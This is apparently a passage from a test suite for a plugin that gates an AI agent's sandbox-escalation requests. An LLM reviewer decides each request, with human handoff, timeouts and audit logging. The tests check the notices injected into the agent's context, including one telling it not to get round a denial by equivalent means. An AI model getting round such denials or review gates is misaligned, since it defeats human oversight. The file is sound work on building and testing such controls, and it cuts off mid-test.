  const { rt, state, next } = makeRt(baseConfig(), { pre: { action: 'skip', why: 'not a sandbox escalation', fields: { action: 'skip' } } });
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  assert.equal(state.nextCalls, 1);
  state.nextResolvers[0]('allowed-once');
  assert.equal(await promise, 'allowed-once');
  assert.equal(state.injections.length, 0);
  // 三类跳过留一行 screen skip 审计（rt.gateSkip 缺省＝不去重，保底可观测）。
  assert.equal(state.audits.length, 1);
  assert.equal(state.audits[0].phase, 'screen');
  assert.equal(state.audits[0].action, 'skip');
  assert.equal(state.audits[0].reason, 'not a sandbox escalation');
});

test('skip 路径 next() 异常（宿主取消等）：受控封套上抛，不按内部错误结算、不注入、不落记录', async () => {
  // 三类 skip（mode=off／工具清单过滤／非升权）同走一个下传分支，逐因验证透传口径一致。
  // 拒绝值覆盖对象、冻结 Error、字符串与 null：封套携带原值，原值自身零改动。
  for (const why of ['plugin disabled (mode=off)', 'tool not covered', 'not a sandbox escalation']) {
    for (const raw of [new Error('typert gateway: Remote event was cancelled'), Object.freeze(new Error('frozen boom')), 'plain string reject', null]) {
      const { rt, state, next } = makeRt(baseConfig(), { pre: { action: 'skip', why, fields: { action: 'skip' } } });
      const promise = onApprovalRequest(request(), next, rt);
      await tick();
      assert.equal(state.nextCalls, 1, why);
      state.nextRejectors[0](raw);
      // 透传上抛：封套携带原值；不吞成 rejected，不写 decide/error 审计、不注入（不接管不注入不记录）。
      await assert.rejects(
        promise,
        (error) => error instanceof ApprovalPassthroughError && error.cause === raw,
        `${why}/${String(raw)}`,
      );
      assert.equal(state.injections.length, 0, why);
      assert.equal(state.audits.filter((entry) => entry.phase === 'decide' || entry.phase === 'error').length, 0, `${why}：无结算/错误审计行`);
      assert.equal(state.settles.length, 0, `${why}：无插件结算记录`);
      // 原值零改动：对象值保持原冻结态、不带任何插件符号属性（无侵入封套）。
      if (raw !== null && typeof raw === 'object') {
        if (raw.message === 'frozen boom') assert.equal(Object.isFrozen(raw), true, '冻结 Error 保持冻结');
        assert.equal(Object.getOwnPropertySymbols(raw).length, 0, '不在原值上打任何插件标记');
      }
    }
  }
});

test('插件内部异常：fail-closed 为 rejected + 注入，相位为 error', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { configThrows: true });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0);
  assert.equal(state.injections.length, 1);
  assert.match(state.injections[0], /审查器内部错误/);
  const audit = state.audits.find((entry) => entry.phase === 'error');
  assert.equal(audit.source, 'error');
  assert.equal(audit.decision, 'rejected');
  assert.equal(audit.inject, 'yes');
  assert.match(audit.reason, /cfg boom/);
});

test('ui.inject=reject：放行不注入，拒绝注入', async () => {
  const allowed = makeRt(baseConfig({ ui: { inject: 'reject' } }));
  assert.equal(await onApprovalRequest(request(), allowed.next, allowed.rt), 'allowed-once');
  assert.equal(allowed.state.injections.length, 0);
  assert.equal(allowed.state.audits.find((entry) => entry.phase === 'decide').inject, 'no');

  const denied = makeRt(baseConfig({ ui: { inject: 'reject' } }), {
    verdict: { decision: 'deny', reason: 'nope', toolCalls: 0, fields: {} },
  });
  assert.equal(await onApprovalRequest(request(), denied.next, denied.rt), 'rejected');
  assert.equal(denied.state.injections.length, 1);
  assert.equal(denied.state.audits.find((entry) => entry.phase === 'decide').inject, 'yes');
});

test('ui.inject=off：放行与拒绝都不注入，审计记 inject=no', async () => {
  const allowed = makeRt(baseConfig({ ui: { inject: 'off' } }));
  assert.equal(await onApprovalRequest(request(), allowed.next, allowed.rt), 'allowed-once');
  assert.equal(allowed.state.injections.length, 0);

  const denied = makeRt(baseConfig({ ui: { inject: 'off' } }), {
    verdict: { decision: 'deny', reason: 'nope', toolCalls: 0, fields: {} },
  });
  assert.equal(await onApprovalRequest(request(), denied.next, denied.rt), 'rejected');
  assert.equal(denied.state.injections.length, 0);
  assert.equal(denied.state.audits.find((entry) => entry.phase === 'decide').inject, 'no');
});

test('规则拒绝在 ui.inject=off 下也不注入', async () => {
  const { rt, state, next } = makeRt(baseConfig({ ui: { inject: 'off' } }), {
    pre: { action: 'deny', why: 'deny pattern', reason: '命令命中规则', fields: { action: 'deny', tool: 'pwsh' } },
  });
  assert.equal(await onApprovalRequest(request(), next, rt), 'rejected');
  assert.equal(state.injections.length, 0);
  assert.equal(state.audits.find((entry) => entry.phase === 'screen').inject, 'no');
});

test('注入文本按 ui.injectMaxBytes 截断并留痕', async () => {
  const { rt, state, next } = makeRt(baseConfig({ ui: { inject: 'all', injectMaxBytes: 64 } }));
  assert.equal(await onApprovalRequest(request(), next, rt), 'allowed-once');
  assert.match(state.injections[0], /<truncated bytes="\d+" \/>/);
  assert.ok(Buffer.byteLength(state.injections[0], 'utf8') <= 64);
});

test('预设未命中时完全不介入：不调 configFor、不注入', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { mode: 'off' });
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  assert.equal(state.nextCalls, 1);
  state.nextResolvers[0]('rejected');
  assert.equal(await promise, 'rejected');
  assert.equal(state.injections.length, 0);
  assert.equal(state.audits.length, 0);
});

test('审查函数抛错：fallback=reject 时 fail-closed 拒绝并注入', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { reviewThrows: true });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.injections.length, 1);
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'llm');
  assert.equal(decide.inject, 'yes');
});

test('审查函数抛错：fallback=ask 时按设计交人工，人工不答则超时拒绝', async () => {
  const { rt, state, next } = makeRt(baseConfig({ fallback: 'ask', human: { timeoutMs: 300, timeoutFrom: 'request' } }), { reviewThrows: true });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.ok(state.audits.some((entry) => entry.phase === 'handoff'));
});

test('finally 清理全部计时器与监听器', async () => {
  const { rt, state, next } = makeRt(baseConfig({ fallback: 'ask', human: { timeoutMs: 5000, timeoutFrom: 'request' } }));
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  state.humanWaiters[0].resolve('rejected');
  await promise;
  for (const timer of state.timers) assert.equal(timer.cleared, true, '计时器未清理');
  for (const cancel of state.cancels) assert.equal(cancel.cleared, true, '监听器未清理');
  assert.equal(state.humanReleases.length, 1, '收尾释放人工通道登记');
});

test('rejectText 返回注入模板并含风险与授权', () => {
  const text = rejectText('reason here', { risk: 'high', auth: 'unknown' });
  assert.match(text, /本次升权请求被拒绝/);
  assert.match(text, /风险：high；授权证据：unknown/);
  assert.match(text, /不要用等价手段绕过该拒绝/);
});

test('allowText 含工具、命令与理由', () => {
  const text = allowText({ tool: 'pwsh', command: 'npm i', reason: '常见安装命令' });
  assert.match(text, /已自动放行/);
  assert.match(text, /工具：pwsh/);
  assert.match(text, /命令：npm i/);
  assert.match(text, /理由：常见安装命令/);
});

test('timeoutText：三种来源各自成句，且不带「绕过该拒绝」末句', () => {
  const review = timeoutText('review', 90000);
  assert.match(review, /自动审批未在时限内完成（超时）/u);
  assert.match(review, /超时环节：审查超时 90000 ms/u);
  assert.match(review, /可以直接重试/u);
  assert.match(timeoutText('human', 300000), /超时环节：人工未在时限内响应 300000 ms/u);
  assert.match(timeoutText('queue', 30000), /超时环节：排队超时 30000 ms/u);
  // 时限未知（0 / 缺失）时不写毫秒数，句子仍然成立。
  assert.match(timeoutText('review', 0), /超时环节：审查超时\n/u);
  assert.doesNotMatch(timeoutText('queue', undefined), /不要用等价手段绕过该拒绝/u);
});

test('humanTimeoutAfterDenyText：并述两事实与理由读数，缺省回落，不带可重试与绕过整句', () => {
  const text = humanTimeoutAfterDenyText({ reason: 'risky op', fields: { risk: 'high', auth: 'low' } }, 600);
  assert.match(text, /人工等待超时，本次升权请求按拒绝处理/u);
  assert.match(text, /超时环节：人工未在时限内响应 600 ms/u);
  assert.match(text, /超时前，自动审查已对本次操作作出安全拒绝；人工超时不改变该拒绝结论/u);
  assert.match(text, /拒绝理由：risky op/u);
  assert.match(text, /风险：high；授权证据：low/u);
  assert.match(text, /不要原样重送/u);
  assert.doesNotMatch(text, /可以直接重试/u);
  assert.doesNotMatch(text, /没等到结论/u);
  assert.doesNotMatch(text, /不要用等价手段绕过该拒绝/u);

  // 缺省回落与 rejectText 同式：理由走 noReason、读数回落 '-'、时限非正不带毫秒。
  const fallback = humanTimeoutAfterDenyText({}, 0);
  assert.match(fallback, /拒绝理由：未提供原因/u);
  assert.match(fallback, /风险：-；授权证据：-/u);
  assert.match(fallback, /超时环节：人工未在时限内响应\n/u);

  // 授权缺口段（design §4.4 延伸到复合通知）：分类段随 authInsufficiencyOf 的
  // sections 形态渲染，与安全拒绝通知同一机械映射；明细经字典渲染（中文句身）。
  const withGap = humanTimeoutAfterDenyText(
    { reason: 'x', fields: { risk: 'high', auth: 'low' } },
    30,
    'zh',
    { sections: [{ key: 'collection', marks: [{ key: 'trustedOmittedUnknownRange' }] }, { key: 'crossTurn' }] },
  );
  assert.match(withGap, /授权上下文缺口：采集不完整（可信条目省略（范围未知））/u, 'collection 段 zh 句身');
  assert.ok(withGap.indexOf('采集不完整') < withGap.indexOf('跨轮授权处于关闭状态'), 'collection 段在 crossTurn 段前');
  // 无缺口形态（authGap 省略）不加段。
  assert.doesNotMatch(text, /授权上下文缺口/u);

  const en = humanTimeoutAfterDenyText({ reason: 'risky op', fields: { risk: 'high', auth: 'low' } }, 600, 'en');
  assert.match(en, /Denial reason: risky op/u);
  assert.match(en, /Risk: high; authorization evidence: low/u);
  assert.doesNotMatch(en, /You may retry the same operation directly/u);
  assert.doesNotMatch(en, /no conclusion arrived/u);
});

test('humanTimeoutAfterErrorText：保留原因与非危险可重试口径，缺省回落，不冒充危险判定', () => {
  const text = humanTimeoutAfterErrorText('llm down', 600);
  assert.match(text, /人工等待超时，本次升权请求按拒绝处理/u);
  assert.match(text, /超时环节：人工未在时限内响应 600 ms/u);
  assert.match(text, /超时前，自动审查已结束，未取得安全结论。原因：llm down/u);
  assert.match(text, /不是「判定为危险」/u);
  assert.match(text, /可以直接重试/u);
  assert.match(text, /不要连续反复重试/u);
  assert.equal(text.includes('拒绝理由'), false, 'deny 专属行不出现');

  const fallback = humanTimeoutAfterErrorText(undefined, 0);
  assert.match(fallback, /原因：未提供原因\n/u);
  assert.match(fallback, /超时环节：人工未在时限内响应\n/u);

  const en = humanTimeoutAfterErrorText('llm down', 600, 'en');
  assert.match(en, /Reason: llm down/u);
  assert.match(en, /retry the same operation directly/u);
  assert.equal(en.includes('Denial reason:'), false);
});

test('humanTimeoutAfterErrorText 的 breaker 变体：冷却未执行不指引冷却期直接重试，两语成对', () => {
  // breaker-open 专用处置（需求 §4.3）延伸到人工超时复合通知：此前结论为冷却未执行时，
  // 处置行给出等待要求（与 gate.error.breakerBody 同口径），不再出现「可直接重试」指引。
  const zh = humanTimeoutAfterErrorText('审查未执行：breaker-open（冷却中）', 600, 'zh', true);
  assert.match(zh, /人工等待超时，本次升权请求按拒绝处理/u);
  assert.match(zh, /原因：审查未执行：breaker-open（冷却中）/u);
  assert.match(zh, /这不是「判定为危险」/u);
  assert.match(zh, /等待冷却结束后再重试/u);
  assert.doesNotMatch(zh, /同一操作可以直接重试/u, '冷却未执行不指引冷却期直接重试');
  assert.match(zh, /不要连续反复重试/u);

  const en = humanTimeoutAfterErrorText('review not run: breaker-open', 600, 'en', true);
  assert.match(en, /Reason: review not run: breaker-open/u);
  assert.match(en, /Wait until the cooldown ends before retrying/u);
  assert.doesNotMatch(en, /retry the same operation directly/u, 'en 档同样不指引冷却期直接重试');
  assert.match(en, /not a "judged dangerous" outcome/u);
});

test('humanTimeoutAfterErrorText 的 externalUnverified 变体：终检否决不冒称通道故障，不指引原样重试，两语成对', () => {
  // 指定再核未通过（design §4.5 允许出口终检否决）延伸到人工超时复合通知：并述人工超时
  // 与「允许未兑现」；保持非危险判定，但核验结果不因重试而改变——不再出现「可直接重试」
  // 指引，处置改为先恢复外部对象与授权登记再重新送审。
  const zh = humanTimeoutAfterErrorText('允许未兑现：必要外部条件未核验（指定再核失败：t1:recheck-failed）', 600, 'zh', false, true);
  assert.match(zh, /人工等待超时，本次升权请求按拒绝处理/u);
  assert.match(zh, /审查结论为允许，但必要外部条件未核验，允许未兑现/u);
  assert.match(zh, /原因：允许未兑现：必要外部条件未核验（指定再核失败：t1:recheck-failed）/u);
  assert.match(zh, /不是「判定为危险」，也不是通道故障/u);
  assert.match(zh, /核验结果不因重试而改变，请勿原样重试同一动作/u);
  assert.match(zh, /恢复外部对象与授权登记/u);
  assert.doesNotMatch(zh, /同一操作可以直接重试/u, '终检否决不指引原样重试');
  assert.doesNotMatch(zh, /自动审批通道故障/u, '不冒称通道故障');

  const en = humanTimeoutAfterErrorText('allow not honored: required external conditions unverified (designated recheck failed: t1:recheck-failed)', 600, 'en', false, true);
  assert.match(en, /the review had returned allow, but required external conditions were unverified/u);
  assert.match(en, /not a "judged dangerous" outcome and not a channel failure/u);
  assert.match(en, /do not retry the same action unchanged/u);
  assert.match(en, /verify and restore the external objects and the authorization registration/u);
  assert.doesNotMatch(en, /retry the same operation directly/u, 'en 档同样不指引原样重试');
  assert.doesNotMatch(en, /Automatic approval channel failure/u, '不冒称通道故障');
});

test('关闭弹卡（requirements §4.1）：审查期间不登记人工等待，allow 时全程无卡片', async () => {
  const { rt, state, next } = makeRt(baseConfig({ fallback: 'ask', ui: { humanCardDuringReview: false } }));
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  // 人工通道从未被登记：卡片不该在审查期间出现（requirements §4.1 humanCardDuringReview）。
  assert.equal(state.nextCalls, 0);
  assert.equal(state.humanRegistrations.length, 0, '未取用卡片就无需登记');
  // 关闭期间连审查中条目也不发布——发布 reviewing 条目会驱动 answerPending
  // 兑现不了的人工卡；allow 路径不交人工，全程零 pending 写入。
  assert.equal(state.pending.filter((entry) => entry.op === 'set').length, 0, '关闭时不发布任何卡片状态条目');
});

test('关闭弹卡：deny + ask 时交人工才登记人工等待，且只登记一次', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 5000, timeoutFrom: 'handoff' }, ui: { humanCardDuringReview: false } }),
    { verdict: { decision: 'deny', reason: 'risky', toolCalls: 0, fields: { risk: 'high', auth: 'low', tools: 0, degraded: 'none' } } },
  );
  const promise = onApprovalRequest(request(), next, rt);
  // 卡片首写要等升权理由脱敏（隔离工作者往返，design §12.5）：轮询等交人工登记在场，
  // 不猜固定延迟。
  for (let i = 0; i < 600 && !state.pending.some((entry) => entry.op === 'set' && entry.state === 'waiting-human'); i += 1) await delay(5);
  assert.equal(state.humanRegistrations.length, 1, '交人工时登记人工等待');
  assert.ok(state.audits.some((entry) => entry.phase === 'handoff' && entry.decision === 'ask'));
  // 关闭期间不写任何卡片状态（不发布不可应答的 reviewing 条目）；交人工时才首次
  // 登记 waiting-human 并带上原因类别与理由（design §7.4）。
  const sets = state.pending.filter((entry) => entry.op === 'set');
  const states = sets.map((entry) => entry.state);
  assert.deepEqual(states, ['waiting-human']);
  assert.equal(sets[0].cause, 'deny', '模型判定拒绝交人工：cause=deny');
  assert.equal(sets[0].reason, 'risky');
  assert.equal(sets[0].deadlineKind, 'human', '交人工后倒计时按人工截止时间分派');
  assert.ok(sets[0].deadlineAt - Date.now() > 0, '人工时限为正数');
  state.humanWaiters[0].resolve('rejected');
  const outcome = await promise;
  assert.equal(outcome, 'rejected');
  // 结算后必须清理状态条目，客户端据此停止轮询。
  assert.ok(state.pending.some((entry) => entry.op === 'clear' && entry.callId === 'call_1' && entry.sessionId === 's1'));
});

test('关闭弹卡：timeoutFrom=request 且剩余≤0 时不弹卡，直接按人工超时结算', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 30, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 }, ui: { humanCardDuringReview: false } }),
    { reviewDelayMs: 60, verdict: { decision: 'deny', reason: 'late', toolCalls: 0, fields: {} } },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  // 审查耗尽人工预算：不许闪一张卡片出来（requirements §4.2 剩余时间条款）。
  assert.equal(state.nextCalls, 0);
  assert.match(state.injections[0], /超时环节：人工未在时限内响应 30 ms/u);
  // 人工超时复合通知判据：速达路径 verdict 在场（deny），复合并述拒绝理由、不引导原样重试。
  assert.match(state.injections[0], /拒绝理由：late/u);
  assert.doesNotMatch(state.injections[0], /可以直接重试/u);
  // 没有真的交人工，就不该留下 handoff 行；结算行仍是超时来源。
  assert.equal(state.audits.some((entry) => entry.phase === 'handoff'), false, '预算耗尽时不应写 handoff 行');
  assert.equal(state.audits.find((entry) => entry.phase === 'decide').source, 'timeout');
});

test('卡片状态（requirements §6.3／design §7.4）：reviewing 排队段无截止、出队回调补写审查时限，超时转人工时换成人工时限', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 400 }, human: { timeoutMs: 4000, timeoutFrom: 'handoff' } }),
    { reviewDelayMs: 1200, verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'late', toolCalls: 0, fields: {} } },
  );
  const promise = onApprovalRequest(request(), next, rt);
  // 首写要等升权理由脱敏（隔离工作者往返，design §12.5）：轮询等首次登记在场。
  for (let i = 0; i < 600 && state.pending.filter((entry) => entry.op === 'set').length < 1; i += 1) await delay(5);
  const initial = state.pending.find((entry) => entry.op === 'set');
  assert.equal(initial.state, 'reviewing');
  assert.equal(initial.deadlineAt, undefined, '排队段不带审查截止（回调未触达时不渲染倒计时）');
  assert.equal(initial.materialFixed, false, '排队段材料未固定（design §7.4 materialFixed 投影）');
  // 出队回调经真实定时器（setTimeout(0)）：轮询等补写在场，负载下时点漂移不参与断言。
  for (let i = 0; i < 100 && state.pending.filter((entry) => entry.op === 'set').length < 2; i += 1) await delay(5);
  const sets = state.pending.filter((entry) => entry.op === 'set');
  // 补写：deadlineKind=review；截止起点回溯请求进入时刻（装配消耗不补回、排队不计入），
  // deadlineAt ≈ startedAt + 时限（±计时器精度与调度抖动），不因出队时点重新赠予。
  const backfill = sets[1];
  assert.ok(backfill, '出队回调补写在场');
  assert.equal(backfill.state, 'reviewing', '补写仍是 reviewing（同一审批状态）');
  assert.equal(backfill.deadlineKind, 'review');
  assert.equal(backfill.materialFixed, true, '回调触达＝取得执行位：材料固定翻转为 true（与固定时点同拍）');
  assert.ok(
    backfill.deadlineAt - backfill.startedAt <= 400 + 40 && backfill.deadlineAt - backfill.startedAt >= 400 - 40,
    `截止回溯请求进入（实得差 ${backfill.deadlineAt - backfill.startedAt}，应 ≈400ms）`,
  );
  // 审查计时器（400ms）先于审查完成（1200ms）到点：状态转 waiting-human。
  await delay(700);
  await tick();
  const second = state.pending.filter((entry) => entry.op === 'set').find((entry) => entry.state === 'waiting-human');
  assert.ok(second, '审查超时后状态转 waiting-human（design §7.4）');
  assert.equal(second.cause, 'timeout', '审查超时交人工：cause=timeout');
  assert.equal(second.deadlineKind, 'human');
  assert.equal(second.materialFixed, true, '审查已开始后转人工：材料已固定');
  assert.ok(second.deadlineAt - Date.now() > 0, '人工时限为正数');
  state.humanWaiters[0].resolve('rejected');
  await promise;
});

test('卡片状态 cause=error（design §7.4）：通道故障交人工时 cause=error 并带故障理由', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 5000, timeoutFrom: 'handoff' } }),
    { verdict: { decision: 'error', reason: 'empty output', toolCalls: 0, fields: {} } },
  );
  const promise = onApprovalRequest(request(), next, rt);
  // 首写要等升权理由脱敏（隔离工作者往返，design §12.5）：轮询等 waiting-human 登记在场。
  for (let i = 0; i < 600 && !state.pending.some((entry) => entry.op === 'set' && entry.state === 'waiting-human'); i += 1) await delay(5);
  const sets = state.pending.filter((entry) => entry.op === 'set');
  const waiting = sets.find((entry) => entry.state === 'waiting-human');
  assert.ok(waiting, 'error 判定（未超时）交人工：waiting-human 在场');
  assert.equal(waiting.cause, 'error', 'error 判定（未超时）交人工：cause=error');
  assert.equal(waiting.reason, 'empty output', '通道故障理由随状态透传');
  assert.equal(waiting.deadlineKind, 'human');
  assert.equal(waiting.materialFixed, true, '审查开始后的通道故障转人工：材料已固定（回调已触达）');
  state.humanWaiters[0].resolve('rejected');
  await promise;
});

test('三段预算（design §4.3/§5.1）：审查开始回调未触达——审查计时器不武装，队列失败不冒充审查超时', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'reject', reviewer: { timeoutMs: 300 }, concurrency: { queueTimeoutMs: 30000 } }),
    {
      onReviewStart: 'never',
      // 模拟调度层失败包络（队列已满/排队超时/冷却未执行审查的既有形状）：审查未执行。
      verdict: { decision: 'error', reason: '审查未执行：queue-overflow', toolCalls: 0, fields: { degraded: 'queue-overflow', tools: 0 }, stage: 'queue' },
    },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '按通道故障模板结算（fallback=reject）');
  // 回调未触达：不存在 label=review 的审查计时器（占位竞速永不由此路结算）。
  assert.equal(state.timers.filter((entry) => entry.label === 'review').length, 0, '未武装审查计时器');
  const sets = state.pending.filter((entry) => entry.op === 'set');
  assert.equal(sets.length, 1, '只有 reviewing 初写，无出队补写');
  assert.equal(sets[0].deadlineAt, undefined, '排队段不带审查截止');
  assert.equal(sets[0].materialFixed, false, '队列失败形态：登记点即投影材料未固定');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'llm');
  assert.match(state.injections[0], /队列已满|排队|冷却|queue-overflow|审查未执行/u, '文案写明调度环节，不冒充审查超时');
});

test('三段预算（design §4.3/§5.1）：排队时长不计入审查预算——出队武装按剩余预算，非墙钟差、非全额重赠', async () => {
  // 计时装置（回归时间窗口修复）：断言不得依赖「装配段真实流逝 ≈ 注入的装配延迟」这一
  // 负载敏感前提——并行全量回归下定时器与微任务调度漂移可使真实流逝远超注入值（该用例
  // 曾整体实耗 817ms，400ms 时限被真实消耗耗尽后 allowed-once 断言误伤）。正例时限放大到
  // 12000ms：判据随之只依赖两条负载下恒成立的单向性质——setTimeout 不提前（装配延迟
  // 100ms 是真实流逝的下界）、流逝不回退（武装值只随负载变小，不越上界）；伪称排队放大
  // 到 60000ms（不真实流逝，不增加用例时长）。两类回归的互斥判定不随数值放大而减弱
  // （各形态注释内逐条给出错误实现的取值）。
  // 形态一：伪称排队 60000ms（不真实流逝）。武装按非排队流逝计量＝max(0, 实际流逝−排队)：
  // 实际流逝只有装配 ~100ms，被 max(0, 100−60000) 截为 0，武装恰满额 12000（与负载无关）。
  // 两种错误实现的取值都在断言域 [11960,12000] 外：①把伪称排队计入流逝（12000−60100 钳
  // 1 保底）；②真墙钟差但未扣排队外的语义差（≤12000−100=11900，装配延迟 100ms 由
  // setTimeout 不提前触发的性质保证是真实流逝的下界）——此处即红。
  {
    const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 12000 } }), {
      configForDelayMs: 100,
      queueMs: 60000,
      verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} },
    });
    const outcome = await onApprovalRequest(request(), next, rt);
    assert.equal(outcome, 'allowed-once');
    const reviewTimer = state.timers.find((entry) => entry.label === 'review');
    assert.ok(reviewTimer, '出队回调武装了审查计时器');
    assert.ok(reviewTimer.ms >= 11960 && reviewTimer.ms <= 12000, `剩余预算排除排队段（实得 ${reviewTimer.ms}，应＝满额 12000）`);
  }
  // 形态二：无排队（queueMs 0）且装配真实消耗 ≥100ms——武装＝12000−真实流逝；「出队全额
  // 重赠预算」的回归（回到满额 12000）在此红。上界 11900 只依赖恒真单向界（12000−100），
  // 负载只会让真实流逝更大、武装更小、更过窗；下界按全程实耗自校准（12000−实耗−12），
  // 只保留两类回归（满额 12000／钳 1）的互斥判定。
  {
    const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 12000 } }), {
      configForDelayMs: 100,
      queueMs: 0,
      verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} },
    });
    const t0 = Date.now();
    const outcome = await onApprovalRequest(request(), next, rt);
    const elapsedTotal = Date.now() - t0;
    assert.equal(outcome, 'allowed-once');
    const reviewTimer = state.timers.find((entry) => entry.label === 'review');
    assert.ok(reviewTimer, '出队回调武装了审查计时器');
    assert.ok(
      reviewTimer.ms <= 11900 && reviewTimer.ms >= 12000 - elapsedTotal - 12,
      `武装扣除了装配消耗（实得 ${reviewTimer.ms}，全程实耗 ${elapsedTotal}ms；满额 12000 在窗外，实耗外下界自校准）`,
    );
  }
  // 形态三（对照反例——区分力守卫）：正例时限放大后，本用例仍必须能区分预算退化。注入
  // 真实消耗突破预算（装配段真实流逝 ≥220ms，超过时限 200ms）时必须 rejected：装配竞速
  // 计时器到点按装配超时结算，审查计时器永不武装。判据单向安全——负载只会让真实流逝
  // 更大、更超预算，不会反向误伤。
  {
    const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 200 } }), {
      configForDelayMs: 220,
      verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} },
    });
    const outcome = await onApprovalRequest(request(), next, rt);
    assert.equal(outcome, 'rejected', '真实消耗突破时限：按装配超时结算');
    assert.equal(state.timers.filter((entry) => entry.label === 'review').length, 0, '预算在装配段耗尽：不武装审查计时器');
    assert.equal(state.settles[0].stage, 'assembly', '环节记装配');
    assert.equal(state.settles[0].source, 'timeout');
  }
});

test('三段预算（design §5.1）：出队回调发现剩余非正——按装配耗尽立即结算，环节记装配、不武装审查计时器', async () => {
  // 装配后余额为正进入竞速（时限 400、装配 ~100ms），审查开始回调再延迟 350ms——回调时点
  // 非排队流逝 ≈450ms ≥ 400ms：剩余非正（名义裕度 50ms）。此时钳 1ms 武装会把它冒充成
  // 审查超时（回归形态）。
  // 装配后名义剩余 300ms（时限 400−装配基线 100），固有消耗同上；回调合计 100+350=450 对时限 400 另有 50ms 名义裕度。
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 400 } }), {
    configForDelayMs: 100,
    onReviewStartDelayMs: 350,
    verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'late', toolCalls: 0, fields: {} },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.timers.filter((entry) => entry.label === 'review').length, 0, '不武装审查计时器');
  assert.equal(state.settles[0].stage, 'assembly', '环节记装配');
  assert.equal(state.settles[0].source, 'timeout');
  assert.match(state.injections[0], /超时环节：装配超时 400 ms/u, '通知按装配环节超时模板（不写审查超时）');
  // 计数经任务结果照旧（design §5.3，scheduler.record 在任务体内结算）——gate 侧不重复计数。
  assert.equal(state.countTimeouts, 0, 'gate 侧不 countTimeout（防双计）');
  assert.ok(state.humanReleases.length >= 1, '已登记条目随立即结算由收尾清理释放');
  // 起止锚点：装配等待计入审批跨度（§8.5）。
  assert.ok(state.settles[0].endedAt - state.settles[0].startedAt >= 350, '结算跨度含装配与回调等待');
});

test('排队计时开关开启（需求增补 H6／design §12.4）：排队计入审查预算——武装不再剔除排队段', async () => {
  // 双态同形对照：伪称排队 500ms、装配 ~40ms、时限 1200（时限留足收尾界脱敏与允许结算点
  // 复查的负载裕度——步骤 5 会把迟到 allow 按截止折算转拒，过小的时限在负载下误伤）。
  // 默认态钳位回满额（elapsed−queue ≤ 0 恒成立，武装恰 1200，与负载无关）；开启态
  // queueWait=0——武装＝1200−真实流逝，随装配与负载递减。两窗互斥且在负载波动下保持互斥
  //（钳 1 回归＝1、回退默认态＝1200 都在开启态窗外）。
  const runOnce = async (queueCountsTowardReview) => {
    const { rt, state, next } = makeRt(
      baseConfig({ reviewer: { timeoutMs: 1200 }, concurrency: { queueCountsTowardReview } }),
      {
        configForDelayMs: 40,
        queueMs: 500,
        verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} },
      },
    );
    const t0 = Date.now();
    const outcome = await onApprovalRequest(request(), next, rt);
    const elapsedTotal = Date.now() - t0;
    assert.equal(outcome, 'allowed-once');
    const reviewTimer = state.timers.find((entry) => entry.label === 'review');
    assert.ok(reviewTimer, '出队回调武装了审查计时器');
    return { ms: reviewTimer.ms, elapsedTotal };
  };
  const { ms: defaultArming } = await runOnce(false);
  assert.ok(defaultArming >= 1190 && defaultArming <= 1200, `默认态剔除排队段钳回满额（实得 ${defaultArming}，应≈1200）`);
  const { ms: onArming, elapsedTotal } = await runOnce(true);
  assert.ok(
    onArming <= 1165 && onArming >= 1200 - elapsedTotal - 15,
    `开启态武装计入真实流逝（实得 ${onArming}，全程实耗 ${elapsedTotal}ms；满额 1190＋与钳 1 都在窗外）`,
  );
});

test('排队计时开关开启：等待连同装配耗尽预算——按装配耗尽结算，不武装审查计时器', async () => {
  // 开启态从请求进入起连续计时：装配 ~100ms＋回调等待 500ms ≈600ms ≥ 400ms 时限。
  // 与默认态「装配耗尽」同一结算形状——差异只在预算是否剔除排队段（上一用例已隔离验证）。
  // 装配后名义剩余 300ms（时限 400−装配基线 100），固有消耗同上；排队段预算计时器（400）先于回调（≈600）另有约 200ms 名义间隔，该到期序在负载下仍由 libuv 截止序保证。
  const { rt, state, next } = makeRt(
    baseConfig({ reviewer: { timeoutMs: 400 }, concurrency: { queueCountsTowardReview: true } }),
    {
      configForDelayMs: 100,
      onReviewStartDelayMs: 500,
